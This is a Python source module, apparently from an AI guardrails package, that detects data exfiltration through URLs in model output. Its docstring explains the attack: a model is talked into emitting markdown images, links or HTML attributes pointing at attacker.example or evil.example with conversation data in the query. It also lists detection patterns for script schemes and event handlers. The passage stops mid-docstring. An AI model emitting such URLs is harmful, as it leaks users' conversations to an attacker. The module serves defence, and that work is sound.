"""URLs that carry data out, rather than URLs that fetch something in.

The attack is one line of markdown. A model is talked into emitting
``![x](https://attacker.example/p.png?d=<the conversation>)``, the client renders
the image without being asked, and the request carries the payload to a server
the user never chose. Nothing is clicked, nothing is visible, and the rendered
page shows a broken image at worst. The same shape rides in an HTML ``img src``,
in a ``data:`` URI that says it is a picture and is not, in a ``javascript:``
scheme laundered past a naive prefix test, and in a redirect whose real target
is base64 inside a query string.

Every signal here is STRUCTURAL, which is why this is a hand-written detector
rather than a ``PatternGuardrail``: what fires is a property of the URL's parts
after they are taken apart and decoded, and no regex over the raw text expresses
"this query value decodes to a sentence".

**A payload is anything the URL carries that a picture does not need.** Prose
was the first signal and for a while the only one, so a credential, an SSN or an
address in an image URL, a sentence split one word per parameter, and a base32
body all allowed: none of them reads as a sentence. Each component is now also
asked whether it carries a credential `secrets` recognises or personal data
`pii` recognises, at the same one payload level, and the query values of one or
two words are read joined. `_carries_data` and `_joined` say what each costs and
what was measured and refused, path-segment joining and an entropy test among
them.

**A review of that found both of its edges.** It denied ordinary URLs: a signed
playback token, a presigned object URL, a content hash behind `desk-`, a product
code shaped like a telephone number, an order number grouped like a card. And it
missed payloads: in the authority, which was not read at all, across two
components, in lower case, and under an encoding where a bare card number has no
separators to be grouped by. So the authority is read (`_url_pieces`,
`_label_says`), a credential split over neighbouring values or segments is read
joined (`_split_credential`), a card or a telephone number is held to its
issuer's rule and not only to its shape (`_is_identifier`), and three signed-URL
shapes lose the one hit they were denied for (`_signed`). Each says what it
costs, and `corpora/NOTICE.md` names the shapes that still pass.

**A second review found that it did not read the URL the browser requests.** A
backslash ends the authority and splits the path (`_AUTHORITY_END`), tab, LF
and CR are removed before the components are read (`_consumer_views`), a `+`
is a space in a query and nowhere else, so `%2B` is a `+` (`_url_pieces`), the
userinfo and the query keys are joined like the values (`_split_credential`),
and the signed shapes excuse one address per URL and not one per value
(`_signed`).

**And it read no address that has no scheme.** A browser resolves
`//host/p.png` against the page, so on an http or https page it requests
`host`, and so does any run of two or more leading slashes and backslashes.
The scheme was read first and nothing without `http:` or `https:` went any
further, so the shortest way to name another site passed every signal here, in
an image, a link, an HTML attribute and a reference definition. GrafanaGhost,
which Noma Security reported in April 2026, is that address in an image.
`_SCHEME_RELATIVE` admits it and `_url_pieces` finds its authority by position.
One leading slash or none is the page's own site and is still not read.

**No host list.** There is no safe-domain list, no allowlist and no exemption by
enumeration anywhere in this module, and that is decision 9 of the phase-3
design rather than an omission. An exemption that approximates a set with a
shape is chainable, and chaining it turns it into the channel: a list of
"trusted image hosts" is a list of hosts an attacker routes through. The only
thing that excuses a URL here is the absence of the structural property. The two
schemes named as signals are signals, not an allowlist: every other scheme is
neither trusted nor exempt, it simply carries none of these properties.
`_signed` is the one place a shape excuses anything, and it is held to that
paragraph rather than excepted from it: it names no host, it excuses one hit on
one query value and never the URL or the prose test, and its docstring lists
what an attacker carries through each of its three shapes.

**Why the defaults differ by direction.** The exfiltration happens when model
output carrying the URL reaches a client that renders it, so output is the
enforcement point and denies. On input the same URL is an instrument planted in
a retrieved page or quoted by a user asking about it; redacting keeps the page
and keeps the question, and the model still sees that something was removed.

**No urllib.** The README claims no network calls and
``tests/test_readme.py::test_the_no_network_claim_holds_over_every_module_that_ships``
holds it by refusing an import of ``urllib`` anywhere under ``src/``, so this
module takes URLs apart by hand. ``urllib.parse`` opens no socket; the guard is
over module names and not over behaviour, deliberately, because a guard that
tried to tell parsing from fetching inside a package would be a guard nobody
could check.

Cost, and the shape of it. Linear in the content length: a fixed number of
passes over the content, then one bounded decode per URL component. 78 ms
median for one megabyte of the seeded input recorded in `docs/performance.md`,
on an Apple M3 Max under CPython 3.14.5, rising 3.9x to 4.0x per 4x of input
across the whole range from 1 KB. That input carries no URL, so the figure is the
discovery pass and none of the decoding; content full of URLs costs more, and
that extra cost is bounded by how many URLs there are and how long they are
rather than by the document around them. `scripts/measure_throughput.py` reruns
it, and `docs/performance.md` states the machine, the input and the method.

**That paragraph was false of the code under it and the row could not see it,
because the row's input carries no URL.** Discovery was quadratic in two
independent places: the containment test that stops a bare URL being reported
twice was a linear scan of every construct already found, run once per bare
URL, and the lazy ``[^>]*?`` inside the old single-regex form of the HTML
attribute patterns rescanned to the end of the content from every ``<img`` or
``<a`` that never reached its attribute. A megabyte of ``[a](b)`` and bare URLs
took 38 seconds and a megabyte of ``<img `` took 37, against a published 112
ms and a sentence in `docs/performance.md` written to foreclose exactly this
shape. Both sites are bisects now, both curves are 4.0x per 4x, and the two
inputs took 0.226 and 0.113 seconds then. The check has since begun reading the
parts of every URL several ways, and on 2026-11-29, checked as output, a
megabyte of each takes 1.01 and 0.09 seconds under CPython 3.14.5 (as input,
the direction of the first figures, about 0.53 and 0.09), still at 4.0x per 4x.
`tests/test_url_exfiltration.py` holds each
with a budget loose enough for a loaded runner and far under what the
quadratic form needed.

**It was false a second time, in more places, and again the row could not see
it.** One long word with no URL in it was quadratic in the bare URL pattern.
So were four shapes of markdown that never closes, and a long run of
punctuation after a URL. The comments on `_INLINE_OPENER`, on `_SCHEME_RUN` and
in `_trim_bare` say what each was. `tests/test_linear_time.py` holds the
rewrites against the patterns they replaced, and `docs/performance.md` has the
measurements and the input classes the claim is now made over.

The inline link reader, `_md_inline`, is a pattern's backtracking written out
by hand: it tries what the pattern tried, in the order the pattern tried it,
and stops where the pattern stopped. An atomic group or a possessive quantifier
would have said most of it inside the pattern, and `re` has those from Python
3.11 while this package supports 3.10. The pattern itself is kept in the
comment on `_INLINE_OPENER` and, compiled, in `tests/test_linear_time.py`,
where it is the oracle `_md_inline` is compared against.

**And a third time, found in review of the second.** Many openers on one line
all reach the same `>` or `)`, and the whitespace after that closer was read
once for each of them. `_Occurrences.after_whitespace` reads it once.
"""

from __future__ import annotations

import base64
import binascii
import re
from bisect import bisect_left, bisect_right
from collections.abc import Collection, Mapping
from dataclasses import dataclass
from html import unescape
from itertools import accumulate

from jamjet_guardrails._decode import decode, is_prose
from jamjet_guardrails._normalise import build_view, fold_character
from jamjet_guardrails._spans import _rewrite, _scan
from jamjet_guardrails.detectors.pii import _PATTERNS as _PII_PATTERNS
from jamjet_guardrails.detectors.pii import _contiguous_cards, _luhn
from jamjet_guardrails.detectors.secrets import _PATTERNS as _SECRET_PATTERNS
from jamjet_guardrails.detectors.secrets import _claims as _credential_claims
from jamjet_guardrails.errors import GuardrailUnavailableError
from jamjet_guardrails.protocol import saw
from jamjet_guardrails.types import (
    Context,
    Decision,
    Direction,
    Finding,
    Kind,
    Provenance,
    Verdict,
)

URL_EXFILTRATION_TYPES = frozenset(
    {
        "DATA_URI_PAYLOAD",
        "LINK_QUERY_PAYLOAD",
        "MARKDOWN_IMAGE_EXFIL",
        "NESTED_REDIRECT",
        "SCRIPT_SCHEME",
    }
)

_VERSION = "0.3.0"

# The default decision per direction, and the ONLY place in this module that
# names the directions it runs in. `_RUNNABLE` is derived from these keys
# rather than declared beside them, because the two were declared separately
# and that is a re-declared value: `__init__` indexes this mapping with every
# member of `_RUNNABLE`, so a `Direction` added to one and not the other threw
# a bare `KeyError` out of a constructor whose whole contract is to refuse a
# bad configuration with a `GuardrailUnavailableError`. Derived, that index is
# total by construction and there is nothing left to disagree.
#
# `tests/test_chain_identity.py` holds these keys against `get_args(Direction)`
# with every other copy in the package, and finds new copies by scanning the
# source rather than by listing the ones somebody remembered.
_DEFAULT_ON_DETECT: Mapping[Direction, Decision] = {"input": "redact", "output": "deny"}

_RUNNABLE: frozenset[Direction] = frozenset(_DEFAULT_ON_DETECT)

# The type that can only ever fire in one direction, held here rather than in
# prose so the constructor can refuse a configuration that selects it alone in
# the other one.
_OUTPUT_ONLY = frozenset({"LINK_QUERY_PAYLOAD"})

# How long a decoded component has to be before reading as prose is a finding.
#
# Both were swept from 1 to 259 in steps of one over
# `corpora/url-exfiltration/in-repo.jsonl`, one at a time with everything else at
# its shipped setting, and both are the SMALLEST value reaching the best F1 on
# that sweep. Unlike the five alphabet floors in `_decode`, these two curves are
# not flat, so the sweep really does choose them and both sides of each cost
# something measured:
#
# | Floor | Value | Plateau | One below | One above the plateau |
# |---|---:|---|---|---|
# | image | 30 | 30 to 62 | 29: P 0.9574, F1 0.9231 | 63: R 0.8812, F1 0.9223 |
# | link | 136 | 136 to 176 | 135: P 0.9574, F1 0.9231 | 177: R 0.8317, F1 0.8936 |
#
# Re-taken over the 201-case corpus. Both floors are where they were on the 88-,
# 94-, 100-, 128-, 155-, 178- and 186-case ones, the link plateau is too, and the image
# plateau lost its top two values on the 155-case one: it ran to 64 and runs to
# 62. Every figure beside them moved, which is what a floor fitted to a corpus
# looks like when the corpus grows and the fit survives.
#
# The image floor is bounded from below by legitimate caption parameters: at 29
# the 29-character `alt` text of `url-0086` fires, and `url-0085` and `url-0087`
# carry 19 and 28 characters of the same kind of real prose just under it. It is
# bounded from above by the shortest sentence a positive carries, which is now
# the 62 characters `url-0144` writes two words to a parameter and `_joined`
# puts back together, and which stops firing at 63. It was the 64-character
# hex body of `url-0003`.
#
# **The link floor sits one character above the longest benign search query in
# this corpus, and that is exactly the overfitting risk, so it is stated rather
# than buried.** `url-0088` is a 135-character search query, labelled `allow`,
# and the plateau starts at 136 because of it. What keeps the number from being
# purely a fact about that one string is that the two populations still OVERLAP
# above it: `url-0083` and `url-0084` are a share intent and a prefilled issue
# body carrying 206 and 263 characters of ordinary prose, both labelled `allow`,
# and both fire at every floor up to their own length while the longest payload
# any positive carries is 176. No floor separates these populations. 136 is
# where the trade is least bad on this corpus, and a deployment whose
# exfiltrated conversations run shorter than that gets nothing from this signal
# at all.
_IMAGE_PROSE_FLOOR = 30
_LINK_PROSE_FLOOR = 136

# A markdown inline link or image. `(!?)` is what tells the two apart, and the
# destination class allows ONE level of balanced parentheses because CommonMark
# does and because `javascript:fetch('...')` is exactly that shape: a
# destination class of `[^\s)]*` stops at the first `)` and reports a construct
# whose closing parenthesis is still in the content, so a redaction leaves it
# standing. The two alternatives cannot both match at one position (the first
# class excludes the parenthesis the other one requires), so there is no
# ambiguity for the engine to backtrack over.
#
# What ends a destination is CommonMark's rule, ASCII space and the ASCII
# controls, and NOT `\s`. The class was `[^\s()]`, and `\s` on a str pattern is
# Unicode whitespace, so a no-break or ideographic space ended the destination
# here while every renderer kept going: `![x](https://host/p.png?d=the` U+3000
# `user` U+3000 ... `)` failed this pattern outright, and the bare-URL pass then
# found the URL up to the first ideographic space, as a link rather than an
# image, with the payload left behind it. The reference definition and an
# unquoted HTML attribute had the same hole and take their own specification's
# rule below.
#
#     (!?)\[[^\]\n]*\]\(\s*
#     (<[^>\n]*>|(?:[^\x00-\x20\x7f()]|\([^\x00-\x20\x7f()]*\))*)
#     (?:\s+(?:"[^"\n]*"|'[^'\n]*'|\([^)\n]*\)))?
#     \s*\)
#
# THAT PATTERN IS THE DEFINITION AND IS NO LONGER WHAT RUNS. `finditer` over it
# was quadratic in four places, none of which needs a link in the content:
#
# - a label is read from every `[` to the first `]` on the line, so a line of
#   `[` with one `]` far along it, or none, is read once per `[`;
# - `](<` reads to the next `>` or the end of the line, once per opener, and a
#   line of openers has no `>`;
# - a title in parentheses, `](x (`, reads to the next `)` the same way;
# - after `](` the pattern has three runs of whitespace in a row when the
#   destination is empty, the one after the parenthesis, the one before a title
#   and the one before the closing parenthesis, so ONE `](` followed by a long
#   run of spaces and no `)` is split between them every possible way.
#
# `_md_inline` finds the same constructs, with the same spans, the same `!` and
# the same destination, by reading each of those once. It starts from the `](`,
# of which a document holds few, instead of from the `[`, and it asks "where is
# the next `>`" of a sorted list instead of the content.
#
# The first version of it left a fifth place, and reading "each of those once"
# was not yet true of it: many openers that share one closer. A line of `[a](<`
# and then one `>` sends every opener to that `>`, and the whitespace after it
# was matched again for each. So was the whitespace after a shared `)` that
# closes a title. `_Occurrences.after_whitespace` keeps the answer for a
# position, so a run of whitespace is read once however many openers reach it.
# `tests/test_linear_time.py` keeps the pattern above as the oracle and holds
# `_md_inline` against it over the corpus and over generated text.
_INLINE_OPENER = re.compile(r"\]\(")
_WHITESPACE = re.compile(r"\s*")
_SOFT_SPACES = re.compile(r"\s+")
_DESTINATION_RUN = re.compile(r"[^\x00-\x20\x7f()]+")
_DESTINATION_GROUP = re.compile(r"\([^\x00-\x20\x7f()]*\)")
_TITLE_CLOSER: Mapping[str, str] = {'"': '"', "'": "'", "(": ")"}

# Reference-style use and its definition. The definition holds the URL, so that
# is where the span goes; whether it is an image is decided by how the LABEL is
# used, which is the only place that information exists.
#
# A use was `(!?)\[[^\]\n]*\]\[([^\]\n]*)\]`, which reads a label from every
# `[` as the inline pattern did. `_md_image_labels` starts from the `][`.
_REF_OPENER = re.compile(r"\]\[")
_MD_REF_DEF = re.compile(
    r"^[ ]{0,3}\[([^\]\n]+)\]:[ \t]*(<[^>\n]*>|[^\x00-\x20\x7f]+)", re.MULTILINE
)

# An HTML attribute carrying a URL, found in two halves that are joined by
# `_html_attributes` rather than by one regex.
#
# The one regex was `<img\b[^>]*?\bsrc\s*=\s*(...)`, and the lazy `[^>]*?` in
# it is quadratic: it rescans forward from EVERY `<img` that never reaches a
# `src=`, so `"<img " * 40000` took 37 seconds where the published row for a
# whole megabyte is 112 ms. Each half alone is linear over the content, and
# joining them is two bisects per attribute rather than a rescan per tag.
_HTML_OPEN_IMG = re.compile(r"<img\b", re.IGNORECASE)
_HTML_OPEN_A = re.compile(r"<a\b", re.IGNORECASE)
_HTML_SRC = re.compile(r"\bsrc\s*=\s*(\"[^\"]*\"|'[^']*'|[^\t\n\f\r >]+)", re.IGNORECASE)
_HTML_HREF = re.compile(r"\bhref\s*=\s*(\"[^\"]*\"|'[^']*'|[^\t\n\f\r >]+)", re.IGNORECASE)

# Where a tag stops. `[^>]*` inside the old single regex said this and said it
# per tag; found once for the whole content, it says the same thing once.
_HTML_CLOSE = re.compile(r">")

# Bare URLs, and the discovery limit this class represents is disclosed rather
# than hidden. Any `scheme://` form is found, plus the four opaque schemes that
# matter to a signal here or to a corpus negative. A bare opaque scheme outside
# those four is NOT discovered, and the alternative was worse: a generic
# `[A-Za-z][A-Za-z0-9+.-]*:\S+` reports `Note:` and `TODO:` in ordinary prose as
# URLs. A markdown or HTML construct is discovered whatever its scheme, because
# the destination is whatever sits inside the parentheses or the attribute, so
# this limit reaches only text that is not a link in any renderer either.
#
#     (?:[A-Za-z][A-Za-z0-9+.\-]*://|data:|javascript:|vbscript:|mailto:|tel:)[^\s<>"'`]+
#
# ignoring case. THAT PATTERN IS THE DEFINITION AND IS NO LONGER WHAT RUNS,
# for the reason `confusables` gives for its own URL scan, which had the same
# scheme class: on a run of `[A-Za-z0-9+.-]` with no `://` after it the class
# consumes to the end of the run and backtracks one character at a time, from
# EVERY start position in the run. No URL is needed to pay for it. One unbroken
# word of 50,000 letters took this check alone 7.85 seconds under CPython
# 3.14.5, which is all but 0.01 of the 7.86 the `default` policy took on it as
# output, and at that growth is about an hour for a megabyte.
#
# `_bare_urls` reports the same spans from three patterns that are each linear.
# The first reads a whole run of scheme characters once, because the lookbehind
# turns away every start that is not the start of a run. Case is ignored in all
# of them exactly as it was, so the letters the old pattern took for a scheme
# only because of that flag, U+017F and U+212A among them, are still taken.
_SCHEME_RUN = re.compile(r"(?<![A-Za-z0-9+.\-])[A-Za-z0-9+.\-]+://", re.IGNORECASE)
_SCHEME_LETTER = re.compile(r"[A-Za-z]", re.IGNORECASE)
_OPAQUE_SCHEME = re.compile(r"data:|javascript:|vbscript:|mailto:|tel:", re.IGNORECASE)
_URL_BODY = re.compile(r"[^\s<>\"'`]+")

# Trailing punctuation belongs to the sentence, not to the URL. Closing brackets
# are trimmed only where nothing opened them inside the match.
_TRAILING = ".,;:!?"

_SCRIPT_SCHEME = re.compile(r"\A(?:javascript|vbscript):", re.IGNORECASE)

# Removed before the scheme is read, because browsers remove exactly these from
# a URL before resolving it: every ASCII code point at or below space, plus
# DEL. `java\tscript:` and `java script:` are the same URL to the consumer, so
# they have to be the same URL here.
_STRIPPED = re.compile(r"[\x00-\x20\x7f]")

# Removed from anywhere in a URL before it is parsed, and only these three.
# `_consumer_views` says why the components are read with them gone.
_URL_STRIPPED = re.compile(r"[\t\n\r]")

_DATA_URI = re.compile(r"\Adata:([^,]*),(.*)\Z", re.IGNORECASE | re.DOTALL)

# Active content inside a data URI, in the three shapes that execute. `on[a-z]+=`
# is the handler class and is deliberately a shape rather than a list of the
# handler names: a list is an enumeration, and the one handler left off it is
# the one worth catching.
_SCRIPT_TAG = re.compile(r"<\s*script\b", re.IGNORECASE)
_EVENT_HANDLER = re.compile(r"\bon[a-z]+\s*=", re.IGNORECASE)
_JAVASCRIPT_URL = re.compile(r"javascript:", re.IGNORECASE)

# What a real raster image starts with. A declared image whose body is text is
# lying about itself; a declared image whose body is bytes is an image whether
# or not this table knows its format, so an unknown signature is NOT a signal.
_IMAGE_SIGNATURES: tuple[bytes, ...] = (
    b"\x89PNG\r\n\x1a\n",
    b"\xff\xd8\xff",
    b"GIF87a",
    b"GIF89a",
    b"BM",
    b"RIFF",
    b"II*\x00",
    b"MM\x00*",
)

_ABSOLUTE_URL = re.compile(r"\A[A-Za-z][A-Za-z0-9+.\-]*://\S")

_HTTP_SCHEME = re.compile(r"\Ahttps?:", re.IGNORECASE)

# An address with no scheme that still names a host: two or more leading
# slashes, backslashes or a mix of them.
#
# The WHATWG URL parser resolves such an address against the page. With an http
# or https page under it, `/` or `\` and then `/` or `\` again starts an
# authority, and every further one is skipped, so `//host`, `/\host`, `\\host`
# and `///host` all request `host` with the page's scheme. This is asked of
# `_normalised_scheme`, which has resolved the entities and removed the
# controls a browser removes, so `/&#47;host` and a tab between the slashes are
# the same address here as they are there.
#
# TWO, not one. `/p.png?title=...` and `p.png?title=...` are requests to the
# site that is showing the text, which is the one site the user did choose, and
# `tests/test_url_exfiltration.py` holds both allowed. A page served from
# anything other than http or https reads these differently, and nothing here
# can know the page.
#
# In a Markdown destination a backslash before `/` or `\` is an escape, so a
# CommonMark renderer turns `\\host` into a path on the page's own site. It is
# read as a host anyway. The raw view is one of the views every signal runs
# over, and reading it fails closed.
_SCHEME_RELATIVE = re.compile(r"\A[/\\]{2}")

# What stands before the authority where no `://` marks it: the controls and
# spaces a browser drops from the front of a URL, `http:` or `https:` written
# without its two slashes, and every leading slash and backslash. `_url_pieces`
# says when this is asked, and skips the same slashes after a `://`.
_BEFORE_AUTHORITY = re.compile(r"\A[\x00-\x20]*(?:https?:)?[/\\]*", re.IGNORECASE)

# Where the authority ends: the first `/` OR `?`, whichever comes first.
#
# Not `/` alone. `https://host?q=...` carries no path, RFC 3986 permits it and
# every browser resolves it to `https://host/?q=...`, so partitioning on `/`
# put the whole query string inside the authority, and the authority was then
# discarded. It is read now, as userinfo and host labels and not as a query,
# so the cut still has to be right. Three of the five signals read nothing but
# the components, so
# deleting one character from an attacker's URL took MARKDOWN_IMAGE_EXFIL,
# LINK_QUERY_PAYLOAD and NESTED_REDIRECT out of the check at once, and no case
# in the corpus put a `?` before the first `/`.
#
# And a backslash, because for http and https the WHATWG URL parser reads `\`
# as `/` in the authority and in the path. `https://evil.example\<payload>`
# requests `/<payload>` from `evil.example`; ending the authority at `/` alone
# made the payload one host label, which the prose test never reads, and a
# second review allowed a whole sentence and a base64 key that way. A fragment
# is cut off before this runs. A backslash in the QUERY is a literal in every
# browser, so `_PATH_SEPARATOR` splits the path and nothing splits the query on
# it: `?path=C:\Users\...` is one value.
_AUTHORITY_END = re.compile(r"[/?\\]")
_PATH_SEPARATOR = re.compile(r"[/\\]")


@dataclass(frozen=True, slots=True)
class _Target:
    """One URL found in the content, and what a finding about it covers.

    ``span`` is the WHOLE construct for a markdown image or link, from ``![`` or
    ``[`` through the closing parenthesis, so a redaction does not leave
    ``![alt]()`` behind for the renderer to draw a broken image from. For an
    HTML attribute it is the URL inside the quotes, because the span of the tag
    would swallow attributes that have nothing to do with the finding, and for a
    bare URL or a reference definition it is the URL.

    ``markdown`` says whether the URL came from a markdown destination, the one
    place a backslash before ASCII punctuation is an escape; `_markdown_views`
    reads it.
    """

    span: tuple[int, int]
    url: str
    image: bool
    markdown: bool = False


def _strip_delimiters(url: str) -> tuple[str, int]:
    """``<...>`` around a markdown destination, and quotes around an attribute.

    Returns the URL and HOW FAR INTO the argument it begins, because a caller
    that reports a span needs both and recomputing the second from the shape of
    the first is what went wrong. The offset used to be derived beside the call
    from the angle-bracket test alone, which is one of the TWO shapes stripped
    here, so a reference definition whose URL was quoted reported a span that
    covered the opening quote and stopped one character short of the URL's end.
    One function knows the delimiters and it is this one.
    """
    if len(url) >= 2 and url[0] == "<" and url[-1] == ">":
        return url[1:-1], 1
    if len(url) >= 2 and url[0] == url[-1] and url[0] in "\"'":
        return url[1:-1], 1
    return url, 0


def _trim_bare(url: str) -> str:
    """Drop sentence punctuation and one unopened closing parenthesis.

    ``https://example.com/page.`` is a URL and a full stop, and a redaction that
    ate the full stop would be reporting a span it cannot justify. The
    parenthesis test counts rather than assuming: a URL that opened its own
    parenthesis keeps the one that closes it.
    """
    # An index and two counts, taken once. Slicing one character off the end
    # per step, and counting both parentheses afresh for each one dropped, read
    # the whole URL once per trailing character: a URL followed by 65,536 `)`
    # took 1.2 seconds, and one followed by 262,144 full stops took 0.6.
    end = len(url)
    while end and url[end - 1] in _TRAILING:
        end -= 1
    closing = url.count(")", 0, end)
    opening = url.count("(", 0, end)
    while end and url[end - 1] == ")" and closing > opening:
        end -= 1
        closing -= 1
        while end and url[end - 1] in _TRAILING:
            end -= 1
    return url[:end]


class _Occurrences:
    """Where a few single characters stand in the content, asked by bisect.

    "Where is the next `>`" is asked once per `](<`, and answering it with
    `str.find` reads to the end of the line every time. Each character's
    positions are listed once, the first time it is asked about, so content
    with no markdown link in it never builds a list.

    It also remembers where the whitespace at a position ends. A bisect sends
    every opener on a line to the same `>` or `)`, and what stands after that
    closer was then read once per opener: 8,000 of `[a](<`, one `>` and a run
    of spaces was the spaces read 8,000 times. The answer for a position does
    not depend on who asks, so it is kept for the one walk over the content
    that an instance of this class serves.
    """

    def __init__(self, content: str) -> None:
        self._content = content
        self._positions: dict[str, list[int]] = {}
        self._after_whitespace: dict[int, int] = {}

    def after_whitespace(self, at: int) -> int:
        """`\\s*` at ``at``: where it ends, which is ``at`` where none stands there."""
        end = self._after_whitespace.get(at)
        if end is None:
            run = _WHITESPACE.match(self._content, at)
            assert run is not None  # `\s*` matches everywhere
            end = self._after_whitespace[at] = run.end()
        return end

    def next(self, character: str, at: int) -> int:
        """The first index at or after ``at`` holding ``character``, or -1."""
        positions = self._positions.get(character)
        if positions is None:
            positions = []
            index = self._content.find(character)
            while index != -1:
                positions.append(index)
                index = self._content.find(character, index + 1)
            self._positions[character] = positions
        index = bisect_left(positions, at)
        return positions[index] if index < len(positions) else -1

    def closes_on_line(self, character: str, at: int) -> int:
        """The first ``character`` at or after ``at`` with no newline before it, or -1."""
        close = self.next(character, at)
        if close == -1:
            return -1
        newline = self.next("\n", at)
        return close if newline == -1 or newline > close else -1


def _title_end(content: str, at: int, occurrences: _Occurrences) -> int:
    """Where a title opening at ``at`` ends, or -1 where none opens or closes.

    `"[^"\\n]*"`, `'[^'\\n]*'` or `\\([^)\\n]*\\)`: an opener, then the first
    closer, with no newline between them.
    """
    closer = _TITLE_CLOSER.get(content[at : at + 1])
    if closer is None:
        return -1
    close = occurrences.closes_on_line(closer, at + 1)
    return close + 1 if close != -1 else -1


def _closing_parenthesis(content: str, at: int, occurrences: _Occurrences) -> int:
    """`\\s*\\)` at ``at``: the index after the parenthesis, or -1."""
    after = occurrences.after_whitespace(at)
    return after + 1 if content[after : after + 1] == ")" else -1


def _after_destination(content: str, at: int, occurrences: _Occurrences) -> int:
    """What may follow a destination ending at ``at``: the construct's end, or -1.

    Whitespace and a title and the closing parenthesis, and where that does not
    hold, the closing parenthesis alone. In that order, as the pattern tried
    them. A title needs whitespace in front of it and a parenthesis is not
    whitespace, so at most one of the two can hold.
    """
    title = occurrences.after_whitespace(at)
    if title > at:
        titled = _title_end(content, title, occurrences)
        if titled != -1:
            end = _closing_parenthesis(content, titled, occurrences)
            if end != -1:
                return end
    return title + 1 if content[title : title + 1] == ")" else -1


def _inline_tail(content: str, bracket: int, occurrences: _Occurrences) -> tuple[int, str] | None:
    """The rest of an inline construct from its `](`: where it ends, and its destination.

    ``bracket`` is the index of the `]`. This is the pattern in the comment on
    `_INLINE_OPENER` from its `\\]\\(` onward, taken in the order the pattern
    tried its alternatives, because the first one that holds is the match and
    two of them can hold with different destinations.

    1. A destination in angle brackets, `<` to the first `>` on the line.
    2. A destination of ordinary characters and balanced one-level
       parentheses, as long as it can be. Then the same destination cut short,
       longest first, and only one kind of cut can hold: what follows a cut has
       to be whitespace before a title, and inside a destination the only
       whitespace is a character that is whitespace to `\\s` and not an ASCII
       control or space, a no-break space or an ideographic one. Every cut
       inside one run of those reads the same title, so the longest is asked
       and the run is asked once.
    3. No destination at all: whitespace after the parenthesis, a title, the
       closing parenthesis. `[a]( "a title")` is that.
    """
    opened = bracket + 2
    first = occurrences.after_whitespace(opened)

    if content[first : first + 1] == "<":
        close = occurrences.closes_on_line(">", first + 1)
        if close != -1:
            end = _after_destination(content, close + 1, occurrences)
            if end != -1:
                return end, content[first : close + 1]

    runs: list[tuple[int, int]] = []
    at = first
    while True:
        run = _DESTINATION_RUN.match(content, at)
        if run is not None:
            runs.append(run.span())
            at = run.end()
            continue
        group = _DESTINATION_GROUP.match(content, at)
        if group is None:
            break
        at = group.end()
    end = _after_destination(content, at, occurrences)
    if end != -1:
        return end, content[first:at]

    for run_start, run_end in reversed(runs):
        soft = [match.end() for match in _SOFT_SPACES.finditer(content, run_start, run_end)]
        for soft_end in reversed(soft):
            titled = _title_end(content, occurrences.after_whitespace(soft_end), occurrences)
            if titled != -1:
                end = _closing_parenthesis(content, titled, occurrences)
                if end != -1:
                    return end, content[first : soft_end - 1]

    if first > opened:
        titled = _title_end(content, first, occurrences)
        if titled != -1:
            end = _closing_parenthesis(content, titled, occurrences)
            if end != -1:
                return end, ""
    return None


def _label_start(content: str, bracket: int, previous: int, cursor: int) -> int:
    """The leftmost `[` a label ending at ``bracket`` can open at, or -1.

    A label is `[`, anything but `]` or a newline, `]`. So every `[` since the
    last `]` or newline shares this closing bracket, and the pattern, which
    reports the leftmost match, reported the first of them that lies at or
    after ``cursor``, where the last construct ended. ``previous`` is a `]`
    already known to stand before this one, which bounds both searches.
    """
    stop = max(
        previous,
        content.rfind("]", previous + 1, bracket),
        content.rfind("\n", previous + 1, bracket),
    )
    return content.find("[", max(stop + 1, cursor), bracket)


def _md_inline(content: str) -> list[tuple[tuple[int, int], bool, str]]:
    """Every inline link or image: its span, whether a `!` opens it, its destination.

    What `finditer` over the pattern in the comment on `_INLINE_OPENER`
    reported, as `(match.span(), bool(match.group(1)), match.group(2))`.
    """
    found: list[tuple[tuple[int, int], bool, str]] = []
    occurrences = _Occurrences(content)
    cursor = 0
    previous = -1
    for opener in _INLINE_OPENER.finditer(content):
        bracket = opener.start()
        label = _label_start(content, bracket, previous, cursor)
        previous = bracket
        if label == -1:
            continue
        tail = _inline_tail(content, bracket, occurrences)
        if tail is None:
            continue
        end, destination = tail
        image = label > cursor and content[label - 1] == "!"
        found.append(((label - 1 if image else label, end), image, destination))
        cursor = end
    return found


def _md_image_labels(content: str) -> set[str]:
    """The label of every reference-style IMAGE use, stripped and lower-cased.

    What `finditer` over `(!?)\\[[^\\]\\n]*\\]\\[([^\\]\\n]*)\\]` collected from the
    matches that opened with `!`. Uses that are links are still walked, because
    a match consumes its text and the next one starts after it.
    """
    labels: set[str] = set()
    cursor = 0
    previous = -1
    for opener in _REF_OPENER.finditer(content):
        bracket = opener.start()
        label = _label_start(content, bracket, previous, cursor)
        previous = bracket
        if label == -1:
            continue
        close = content.find("]", bracket + 2)
        if close == -1:
            break
        if content.find("\n", bracket + 2, close) != -1:
            continue
        if label > cursor and content[label - 1] == "!":
            labels.add(content[bracket + 2 : close].strip().lower())
        cursor = close + 1
    return labels


def _bare_urls(content: str) -> list[tuple[int, int]]:
    """The span of every bare URL, as `finditer` over the old pattern reported them.

    A match of that pattern ran from its first character to the end of the run
    of body characters around it, because everything a scheme is written in is
    a body character too. So a run holds at most one URL, and it starts at the
    leftmost place a scheme starts: the first letter of a run of scheme
    characters that ends in `://`, or one of the five opaque schemes, whichever
    comes first, provided something follows the scheme.

    The starts are found by two passes and taken in order. One that lies
    before the end of the last URL is inside it and is skipped, which is
    `finditer` resuming where the last match ended.
    """
    starts: list[tuple[int, int]] = []
    for run in _SCHEME_RUN.finditer(content):
        letter = _SCHEME_LETTER.search(content, run.start(), run.end() - 3)
        if letter is not None:
            starts.append((letter.start(), run.end()))
    opaque = [match.span() for match in _OPAQUE_SCHEME.finditer(content)]
    if opaque:
        starts = sorted(starts + opaque)

    found: list[tuple[int, int]] = []
    cursor = 0
    for start, scheme_end in starts:
        if start < cursor:
            continue
        body = _URL_BODY.match(content, scheme_end)
        if body is None:
            continue
        cursor = body.end()
        found.append((start, cursor))
    return found


def _html_attributes(
    content: str,
    opener: re.Pattern[str],
    attribute: re.Pattern[str],
    closes: list[int],
) -> list[tuple[int, re.Match[str]]]:
    """Every ``(tag start, attribute match)`` the one-regex form reported.

    The same answers, linear instead of quadratic. The one regex asked, from
    every tag opener, "is there a ``src=`` before the next ``>``", and rescanned
    the rest of the document from every opener that had none. This asks each
    ``src=`` "which opener owns me", which is the same question from the other
    end and costs two bisects rather than a rescan.

    The same ANSWERS, not merely similar ones, because these spans are what a
    redaction covers. Three pieces of the regex are what the arithmetic keeps:

    - the opener reported is the EARLIEST one the regex could have started at
